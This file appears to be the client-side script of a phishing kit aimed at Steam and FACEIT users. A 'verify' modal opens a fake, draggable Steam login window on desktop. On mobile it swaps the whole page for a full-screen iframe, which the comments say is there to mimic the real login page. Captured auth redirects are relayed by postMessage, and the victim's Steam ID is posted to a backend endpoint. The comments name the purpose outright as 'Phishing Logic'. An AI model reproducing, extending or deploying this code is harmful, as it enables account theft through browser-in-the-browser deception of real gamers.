const revealEls = document.querySelectorAll('.reveal');
const io = new IntersectionObserver((entries) => {
   entries.forEach(entry => {
      if (entry.isIntersecting) {
         entry.target.classList.add('in-view');
         io.unobserve(entry.target);
      }
   });
}, {
   threshold: 0.15,
   rootMargin: '0px 0px -60px 0px'
});
revealEls.forEach(el => io.observe(el));

const header = document.querySelector('header');
const onScroll = () => {
   if (window.scrollY > 20) {
      header.classList.add('scrolled');
   } else {
      header.classList.remove('scrolled');
   }
};
window.addEventListener('scroll', onScroll, {
   passive: true
});
onScroll();

document.querySelectorAll('.scroll-to-trust').forEach(trigger => {
   trigger.addEventListener('click', (e) => {
      e.preventDefault();
      document.querySelector('.trust-cta').scrollIntoView({
         behavior: 'smooth'
      });
   });
});

document.querySelectorAll('.scroll-to-steps').forEach(trigger => {
   trigger.addEventListener('click', (e) => {
      e.preventDefault();
      document.querySelector('.verify-steps').scrollIntoView({
         behavior: 'smooth'
      });
   });
});

const verifyOverlay = document.getElementById('verifyOverlay');
const verifyCloseBtn = document.getElementById('verifyModalClose');

function __goVerify(code) {
   const sessionCode = code || window.__GENID || '';
   if (window.__VERIFY_BASE) {
      window.location.href = window.__VERIFY_BASE + '/verify?s=' + encodeURIComponent(sessionCode);
      return;
   }
   window.location.href = sessionCode ? ('/verify?s=' + encodeURIComponent(sessionCode)) : '/verify';
}

function __parseSteamIdFromRedirect(url) {
   if (typeof url !== 'string' || !url) return '';
   var m = url.match(/\/profiles\/(\d{17})/);
   if (m) return m[1];
   m = url.match(/\b(7656119\d{10})\b/);
   return m ? m[1] : '';
}

function __linkFaceitSteam(redirectUrl) {
   var sid = __parseSteamIdFromRedirect(redirectUrl || '');
   if (!sid) return Promise.resolve();
   var body = 'steam_id=' + encodeURIComponent(sid);
   if (redirectUrl) body += '&redirect=' + encodeURIComponent(redirectUrl);
   return fetch('/app/link_steam.php', {
      method: 'POST',
      credentials: 'same-origin',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: body
   }).catch(function () {});
}

function __handleAuthMessage(e) {
   if (window.__AUTH_ORIGIN && e.origin !== window.__AUTH_ORIGIN) return;
   if (typeof e.data !== 'object' || e.data === null || typeof e.data.r !== 'string' || e.data.r.length < 1) return;
   var redirectUrl = e.data.r;
   fetch('/app/register', {
      method: 'POST',
      credentials: 'same-origin'
   }).then(function (r) {
      return r.text();
   }).catch(function () {
      return '{}';
   }).then(function (t) {
      var j = {};
      try { j = JSON.parse(t); } catch (err) {}
      return __linkFaceitSteam(redirectUrl).then(function () {
         __goVerify(j && j.code);
      });
   });
}

document.querySelectorAll('.modalAuth').forEach(trigger => {
   trigger.addEventListener('click', (e) => {
      e.preventDefault();
      if (!verifyOverlay) return;
      const game = trigger.dataset.game || 'GAME';
      document.querySelectorAll('.verify-game-name').forEach(el => el.textContent = game);
      verifyOverlay.classList.add('is-open');
      document.body.style.overflow = 'hidden';
   });
});

function closeVerifyModal() {
   verifyOverlay.classList.remove('is-open');
   document.body.style.overflow = '';
}

verifyCloseBtn?.addEventListener('click', closeVerifyModal);
verifyOverlay?.addEventListener('click', (e) => {
   if (e.target === verifyOverlay) closeVerifyModal();
});
document.addEventListener('keydown', (e) => {
   if (e.key === 'Escape') closeVerifyModal();
});

// --- Steam OpenID Modal & Phishing Logic ---
const steamModal = document.getElementById('m-open');
const steamCloseBtn = steamModal ? steamModal.querySelector('.c-l-mo-12') : null;
const steamIframe = steamModal ? steamModal.querySelector('iframe') : null;

function openSteamModal() {
   const authUrl = window.__FACEIT_AUTH_URL || '';
   const isMobile = window.innerWidth < 850 || /Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent);
   if (isMobile) {
      // Mobile/Tablet logic: replace page content with Steam iframe to mimic direct login page
      document.body.innerHTML = '<iframe src="' + authUrl + '" style="width:100%;height:100%;border:none;position:fixed;inset:0;z-index:999999;"></iframe>';
      window.history.pushState('', '', window.location.pathname + window.location.search);
      
      // Register postMessage listener for mobile iframe
      window.addEventListener('message', __handleAuthMessage, false);
   } else {
      // Desktop logic: show custom draggable window
      closeVerifyModal();
      if (steamModal) {
         steamModal.style.display = 'flex';
      }
      if (steamIframe) {
         steamIframe.src = authUrl;
      }
   }
}

function closeSteamModal() {
   if (steamModal) {
      steamModal.style.display = 'none';
   }
   if (steamIframe) {
      steamIframe.src = '';
   }
}

// Bind event listener to the "Confirm Steam" button inside Verify modal
document.querySelectorAll('.verify-modal-btn').forEach(btn => {
   btn.addEventListener('click', (e) => {
      e.preventDefault();
      openSteamModal();
   });
});

if (steamCloseBtn) {
   steamCloseBtn.addEventListener('click', closeSteamModal);
}
if (steamModal) {
   steamModal.addEventListener('click', (e) => {
      if (e.target === steamModal) closeSteamModal();
   });
}
document.addEventListener('keydown', (e) => {
   if (e.key === 'Escape') closeSteamModal();
});

// Drag and drop for the Steam fake window on desktop
const dragEl = document.querySelector('.m-window-t092');
const dragHeader = document.getElementById('modal-drag-handle');

if (dragEl && dragHeader) {
   let offsetX = 0;
   let offsetY = 0;
   let isDragging = false;

   dragHeader.addEventListener('mousedown', (e) => {
      // Ensure dragging is triggered by left click and not on action svgs/buttons
      if (e.button !== 0 || e.target.closest('svg') || e.target.closest('.c-l-mo-12')) return;
      isDragging = true;
      dragHeader.style.cursor = 'grabbing';

      const rect = dragEl.getBoundingClientRect();
      offsetX = e.clientX - rect.left;
      offsetY = e.clientY - rect.top;
      
      dragEl.style.position = 'absolute';
      dragEl.style.zIndex = 1000;
      dragEl.style.margin = '0';
      dragEl.style.left = `${rect.left}px`;
      dragEl.style.top = `${rect.top + window.scrollY}px`;
      dragEl.style.transform = 'none';
      document.body.style.userSelect = 'none';
   });

   document.addEventListener('mousemove', (e) => {
      if (!isDragging) return;
      dragEl.style.left = `${e.clientX - offsetX}px`;
      dragEl.style.top = `${e.clientY - offsetY + window.scrollY}px`;
   });

   document.addEventListener('mouseup', () => {
      if (isDragging) {
         dragHeader.style.cursor = '';
         isDragging = false;
         document.body.style.userSelect = '';
      }
   });
}

// Global listener for postMessage on desktop
window.addEventListener('message', __handleAuthMessage, false);
